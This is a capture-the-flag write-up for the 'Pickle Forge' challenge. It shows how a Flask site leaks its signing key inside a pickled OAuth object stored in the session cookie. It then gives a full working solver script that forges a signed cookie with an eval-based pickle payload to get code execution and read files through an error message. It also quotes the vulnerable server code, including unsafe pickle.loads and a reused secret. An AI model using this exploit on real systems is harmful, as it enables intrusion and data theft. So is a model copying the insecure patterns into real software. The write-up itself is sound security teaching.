# Pickle Forge — Misc (id 55)

> A quiet museum. A missing flag. Go find it.
>
> A little bit guessy.
>
> **Author:** H4ds

The service is a Flask website: the **Ashcombe Museum**, with public pages (visits, exhibitions, collection, news…) and a members' area reachable at `/login`. The challenge name, "Pickle Forge", and the line "A little bit guessy" already point in the right direction: we need to spot a pickled object somewhere, then figure out where the secret that lets us forge our own is hidden.

## A JavaScript-free museum and a doomed login flow

The site is a plain showcase website with no JavaScript. The "Members" link points to `/login?return_url=%2F`. Following `/login` redirects us to:

```text
/sso/authorize?state=<random value>
```

The authorization page contains a POST form with a hidden `state` field. Submitting it sends the server to:

```text
/login/callback?code=<code>&state=<state>
```

which then answers **400 Bad request: unable to complete sign-in**. The server source obtained later confirms that token exchange is deliberately not implemented: a normal login can never complete. So there is no point trying to "fix" the OAuth flow or brute-force a password; what matters is what the server stores in the session cookie during that flow.

## The Flask cookie can be read without the key

After `GET /login`, the server sets a `session` cookie. Flask signs that cookie with `itsdangerous`, but its content is **not encrypted**: it is JSON compressed with zlib and then base64url-encoded, followed by the timestamp and signature. We can therefore read the payload without knowing the key:

```python
import base64, zlib, json
parts = cookie.split(".")
payload = parts[1] if parts[0] == "" else parts[0]
payload += "=" * (-len(payload) % 4)
data = json.loads(zlib.decompress(base64.urlsafe_b64decode(payload)))
```

We get (among other things):

```python
{
  "_permanent": True,
  "am_sso_csrf_token": "<state>",
  "am_sso_flow_<state>": {
    " b": "gASVxQ0AAAAAAACMCF9fbWFpbl9flIwJT0F1dGhGbG93..."
  }
}
```

The `" b"` key is how Flask's JSON serializer (`TaggedJSONSerializer`) encodes a `bytes` object: an object serialized with `pickle` and then base64-encoded.

Decoding that base64 and deserializing it with a homemade unpickler (the expected class is `__main__.OAuthFlow`) reveals the `OAuthFlow` object created by the application:

```python
OAuthFlow(
  client_id='pickle-forge.apps.ashcombe.test',
  client_secret='ashcombe-sso-client-secret-7f3d9a2c',
  redirect_uri='http://misc-pickleforge.challenges.bsides.shellmates.club/login/callback',
  state='<state>',
  return_url='/',
  metadata='ashcombe-sso-flow-metadata|' * 120,   # padding for compression
)
```

The interesting part is the **`client_secret`**: `ashcombe-sso-client-secret-7f3d9a2c`. The repeated `metadata` field acts as padding to keep cookie compression predictable, but it is not what we are after here.

## The little "guess": the SSO secret is also the Flask key

The title "Pickle Forge" and the phrase "A little bit guessy" suddenly make complete sense:

- the OAuth flow contains a **pickled** object in the session;
- the `client_secret` sits in clear text inside that pickle;
- the application reuses that same secret as Flask's **`app.secret_key`**.

It is written plainly in the server code (`server_app.txt`, retrieved through the exploit):

```python
SSO_CLIENT_ID = "pickle-forge.apps.ashcombe.test"
SSO_CLIENT_SECRET = "ashcombe-sso-client-secret-7f3d9a2c"

app = Flask(__name__)
app.secret_key = SSO_CLIENT_SECRET
```

And the callback performs unsafe deserialization:

```python
flow = pickle.loads(serialized_flow)
if not isinstance(flow, OAuthFlow):
    abort(400, description=f"unexpected oauth flow object: {flow!r}")
```

Two things follow immediately. With the key `ashcombe-sso-client-secret-7f3d9a2c`, we can **re-sign our own Flask session cookies** and therefore inject an arbitrary `bytes` object into `am_sso_flow_<state>`. And since the callback feeds that content to `pickle.loads()`, we get arbitrary code execution. Better still, when the object has an unexpected type, the error message **prints `repr(flow)`**, giving us an output channel for whatever our code returns.

## Forging a cookie that runs code

The Flask cookie format used here is `URLSafeTimedSerializer(secret, salt="cookie-session", signer_kwargs={"key_derivation": "hmac", "digest_method": "sha1"})`. To inject a `bytes` value into the session, we build a dictionary `{" b": base64(pickle)}`: when loaded, Flask's `TaggedJSONSerializer` turns it back into `bytes`. One subtlety: the `"am_sso_flow_<state>"` key must match the `state` sent in the URL and the `am_sso_csrf_token` value, otherwise the callback rejects the request before ever reaching `pickle.loads`.

The payload relies on `__reduce__`:

```python
class R:
    def __init__(self, code):
        self.code = code
    def __reduce__(self):
        return (eval, (self.code,))
```

When `pickle.loads` runs, Python therefore calls `eval(expr)`. I send the request:

```text
/login/callback?code=x&state=forge1234567890
```

with a signed cookie containing `R("open('/flag.txt').read()")`. The callback runs `eval`, gets the flag string, then `isinstance(flow, OAuthFlow)` is false and the server responds:

```text
unexpected oauth flow object: 'shellmates{p1ckl3_f0rg3d_s3ss10n_rc3}\n'
```

That's it: the flag is readable straight from the 400 error body. The full reproducible script lives in [`solve.py`](../../../challenges/misc/pickle-forge/solve.py). It first decodes the cookie from the legitimate flow to extract the secret, then forges the malicious cookie, triggers the callback and cleans up the output (Python `repr`) to print the result.

```text
$ python3 solve.py
[+] state = ...
[+] OAuthFlow.client_id     = pickle-forge.apps.ashcombe.test
[+] OAuthFlow.client_secret = ashcombe-sso-client-secret-7f3d9a2c  (== SECRET_KEY Flask)
[+] résultat de eval("open('/flag.txt').read()") :
shellmates{p1ckl3_f0rg3d_s3ss10n_rc3}
```

## The full script

The solver takes a Python expression as an argument (defaulting to `open('/flag.txt').read()`), which also makes it possible to retrieve the server code with `python3 solve.py "open('/app/app.py').read()"`.

```python
#!/usr/bin/env python3
"""Pickle Forge — solveur complet.

1. Ouvre la page /login : le serveur place dans le cookie de session Flask un
   objet OAuthFlow sérialisé avec pickle, encodé en base64.
2. On décode ce pickle SANS secret (simple base64 + zlib sur le cookie Flask)
   pour récupérer le client_secret SSO.
3. Ce client_secret est réutilisé comme SECRET_KEY Flask : on peut donc
   re-signer notre propre cookie de session.
4. On forge une session contenant un pickle malveillant ; /login/callback
   appelle pickle.loads() et exécute notre code. Le message d'erreur 400
   reflète l'objet restauré (f"unexpected oauth flow object: {flow!r}") :
   on s'en sert comme canal de sortie pour lire /flag.txt.

Usage :
    python3 solve.py                    # lit /flag.txt
    python3 solve.py "open('/app/app.py').read()"
"""
import base64
import html
import io
import pickle
import re
import sys
import zlib

import requests
from itsdangerous import URLSafeTimedSerializer

BASE = "https://misc-pickleforge.challenges.bsides.shellmates.club"


class OAuthFlow:
    pass


class Unpickler(pickle.Unpickler):
    def find_class(self, module, name):
        if module == "__main__" and name == "OAuthFlow":
            return OAuthFlow
        return super().find_class(module, name)


def decode_flask_cookie(cookie: str) -> dict:
    """Décode le payload zlib+base64 d'un cookie de session Flask (sans vérifier la signature)."""
    parts = cookie.split(".")
    payload = parts[1] if parts[0] == "" else parts[0]
    payload += "=" * (-len(payload) % 4)
    return __import__("json").loads(zlib.decompress(base64.urlsafe_b64decode(payload)))


def extract_client_secret() -> str:
    s = requests.Session()
    r = s.get(BASE + "/login", allow_redirects=True, timeout=20)
    state = re.search(r'name="state" value="([^"]+)"', r.text).group(1)
    sess = decode_flask_cookie(s.cookies["session"])
    flow_key = next(k for k in sess if k.startswith("am_sso_flow_"))
    blob = sess[flow_key][" b"]
    flow = Unpickler(io.BytesIO(base64.b64decode(blob))).load()
    print(f"[+] state = {state}")
    print(f"[+] OAuthFlow.client_id     = {flow.client_id}")
    print(f"[+] OAuthFlow.client_secret = {flow.client_secret}  (== SECRET_KEY Flask)")
    return flow.client_secret


class R:
    """Objet dont le __reduce__ exécute eval(code) au moment du pickle.loads."""
    def __init__(self, code):
        self.code = code

    def __reduce__(self):
        return (eval, (self.code,))


def exfil(secret: str, expr: str) -> str:
    ser = URLSafeTimedSerializer(
        secret, salt="cookie-session",
        signer_kwargs={"key_derivation": "hmac", "digest_method": "sha1"},
    )
    payload = base64.b64encode(pickle.dumps(R(expr), protocol=4)).decode()
    state = "forge1234567890"
    # Flask's TaggedJSONSerializer décode {" b": ...} en bytes au chargement.
    session = {
        "_permanent": True,
        "am_sso_csrf_token": state,
        "am_sso_flow_" + state: {" b": payload},
    }
    s = requests.Session()
    s.cookies.set("session", ser.dumps(session),
                  domain="misc-pickleforge.challenges.bsides.shellmates.club", path="/")
    r = s.get(BASE + "/login/callback", params={"code": "x", "state": state}, timeout=20)
    m = re.search(r'<pre class="msg">(.*?)</pre>', r.text, re.S)
    out = html.unescape(m.group(1)) if m else r.text[:500]
    # Le serveur affiche : unexpected oauth flow object: '<résultat>'
    prefix = "unexpected oauth flow object: "
    if out.startswith(prefix):
        out = out[len(prefix):]
        try:
            out = eval(out)  # repr Python -> valeur
        except Exception:
            pass
    return out


if __name__ == "__main__":
    expr = sys.argv[1] if len(sys.argv) > 1 else "open('/flag.txt').read()"
    secret = extract_client_secret()
    result = exfil(secret, expr)
    print(f"[+] résultat de eval({expr!r}) :")
    print(result)
```

## The flag

```text
shellmates{p1ckl3_f0rg3d_s3ss10n_rc3}
```
